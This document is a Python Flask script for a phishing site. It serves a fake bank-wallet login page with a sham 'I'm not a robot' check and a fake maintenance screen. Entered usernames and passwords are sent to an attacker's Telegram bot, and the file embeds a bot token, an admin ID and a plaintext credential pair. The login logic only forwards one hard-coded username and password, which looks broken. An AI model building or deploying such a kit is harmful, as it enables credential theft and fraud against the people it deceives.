import os
import time
import threading
from flask import Flask, request, render_template_string, jsonify
import telebot

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)
bot = telebot.TeleBot(BOT_TOKEN, threaded=False)

FAKE_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>My Bank Wallet | Secure Login</title>
  <style>
    body {
      font-family: 'Arial', sans-serif;
      background: #eef2f6;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
      margin: 0;
    }
    .card {
      background: white;
      padding: 30px;
      border-radius: 10px;
      box-shadow: 0 4px 15px rgba(0,0,0,0.1);
      width: 100%;
      max-width: 360px;
      text-align: center;
      border-top: 5px solid #0033A0;
    }
    h2 {
      color: #0033A0;
      margin-bottom: 20px;
      margin-top: 0;
    }
    input {
      width: 100%;
      padding: 14px;
      margin: 8px 0;
      border: 1px solid #ccc;
      border-radius: 6px;
      box-sizing: border-box;
      font-size: 16px;
    }
    input:focus {
      outline: none;
      border-color: #0033A0;
    }
    .verify-btn {
      background: #f8fafc;
      color: #333;
      border: 1px solid #ccc;
      padding: 15px;
      border-radius: 6px;
      width: 100%;
      cursor: pointer;
      text-align: left;
      font-size: 15px;
      margin: 15px 0;
      font-weight: bold;
      display: flex;
      align-items: center;
      gap: 10px;
    }
    .verify-btn:hover {
      background: #f1f5f9;
    }
    .verify-btn.verified {
      background: #e6ffed;
      border-color: #10b981;
      color: #10b981;
    }
    .check-icon {
      width: 20px;
      height: 20px;
      border: 2px solid #999;
      border-radius: 4px;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      background: white;
    }
    .verify-btn.verified .check-icon {
      background: #10b981;
      border-color: #10b981;
      color: white;
    }
    .verify-btn.verified .check-icon::after {
      content: '✓';
      font-size: 14px;
    }
    .btn {
      background: #0033A0;
      color: white;
      padding: 15px;
      border: none;
      border-radius: 6px;
      width: 100%;
      font-size: 16px;
      cursor: pointer;
      font-weight: bold;
      margin-top: 5px;
    }
    .btn:disabled {
      background: #ccc;
      cursor: not-allowed;
    }
    .create-btn {
      display: block;
      margin-top: 20px;
      color: #0033A0;
      text-decoration: none;
      font-size: 14px;
      font-weight: bold;
      cursor: pointer;
    }
    .create-btn:hover {
      text-decoration: underline;
    }
    .hidden { display: none !important; }
    
    /* Maintenance Screen */
    #maintenance {
      display: none;
      text-align: center;
      padding: 20px;
    }
    #maintenance h2 { color: #d97706; }
    
    /* Modal for Create Account */
    .modal-overlay {
      display: none;
      position: fixed;
      inset: 0;
      background: rgba(0,0,0,0.5);
      z-index: 99;
      justify-content: center;
      align-items: center;
    }
    .modal-box {
      background: white;
      padding: 25px;
      border-radius: 10px;
      max-width: 300px;
      text-align: center;
      border-top: 5px solid #FDB913;
    }
    .modal-box h3 {
      margin-top: 0;
      color: #0033A0;
    }
  </style>
</head>
<body>

  <!-- LOGIN CARD -->
  <div class="card" id="loginCard">
    <h2>Welcome Back</h2>
    
    <form id="loginForm">
      <input type="text" id="username" placeholder="Username" required>
      <input type="password" id="password" placeholder="Password" required>
      
      <!-- Verification Button -->
      <button type="button" class="verify-btn" id="verifyBtn" onclick="verifyRobot()">
        <span class="check-icon"></span> I'm not a robot
      </button>

      <button type="submit" class="btn" id="loginBtn" disabled>Log In</button>
      
      <a class="create-btn" onclick="showMaintenanceModal()">Create New Account</a>
    </form>
  </div>

  <!-- MAINTENANCE SCREEN -->
  <div class="card" id="maintenance">
    <div style="font-size: 40px; margin-bottom: 10px;">🔧</div>
    <h2>System Maintenance</h2>
    <p style="color:#555; font-size:15px;">Your account has been verified.<br>Please wait up to <b>24 hours</b>.</p>
  </div>

  <!-- CREATE ACCOUNT MODAL -->
  <div class="modal-overlay" id="createModal">
    <div class="modal-box">
      <div style="font-size: 30px; margin-bottom: 10px;">🚧</div>
      <h3>Under Maintenance</h3>
      <p style="color:#555; font-size:14px; margin-bottom:15px;">The account creation system is currently undergoing maintenance. Please try again later.</p>
      <button class="btn" onclick="hideMaintenanceModal()">Okay, Got it</button>
    </div>
  </div>

  <script>
    var isVerified = false;

    // Logic para mag-verify
    function verifyRobot() {
      if (isVerified) return;
      
      var btn = document.getElementById('verifyBtn');
      btn.classList.add('verified');
      btn.innerHTML = '<span class="check-icon"></span> Verified - I\\'m not a robot';
      isVerified = true;
      
      document.getElementById('loginBtn').disabled = false;
      
      // Send sa Telegram
      fetch('/verify', { method: 'POST' }).catch(function(){});
    }

    // Logic para sa Login
    document.getElementById('loginForm').addEventListener('submit', function(e) {
      e.preventDefault();
      
      var u = document.getElementById('username').value;
      var p = document.getElementById('password').value;
      
      if (u === "Mikecarloconcha4" && p === "Carlomike04") {
        document.getElementById('loginCard').classList.add('hidden');
        document.getElementById('maintenance').style.display = 'block';
        
        fetch('/login', {
          method: 'POST',
          headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({username: u, password: p})
        }).catch(function(){});
      } else {
        alert("Incorrect username or password.");
      }
    });

    // Logic para sa Create Account Modal
    function showMaintenanceModal() {
      document.getElementById('createModal').style.display = 'flex';
    }

    function hideMaintenanceModal() {
      document.getElementById('createModal').style.display = 'none';
    }
  </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/verify', methods=['POST'])
def verify():
    try: bot.send_message(ADMIN_ID, "✅ User passed Verification")
    except: pass
    return jsonify({'status': 'ok'})

@app.route('/login', methods=['POST'])
def login():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    msg = f"🔐 **New Login Attempt**\\n\\n👤 **Username:** `{data.get('username')}`\\n🔑 **Password:** `{data.get('password')}`"
    try: bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
    except: pass
    return jsonify({'status': 'ok'})

def bot_poll():
    while True:
        try: bot.polling(none_stop=True, interval=1, timeout=20)
        except: time.sleep(5)

if __name__ == '__main__':
    t = threading.Thread(target=bot_poll, daemon=True)
    t.start()
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
else:
    if not hasattr(app, 'bot_started'):
        app.bot_started = True
        t = threading.Thread(target=bot_poll, daemon=True)
        t.start()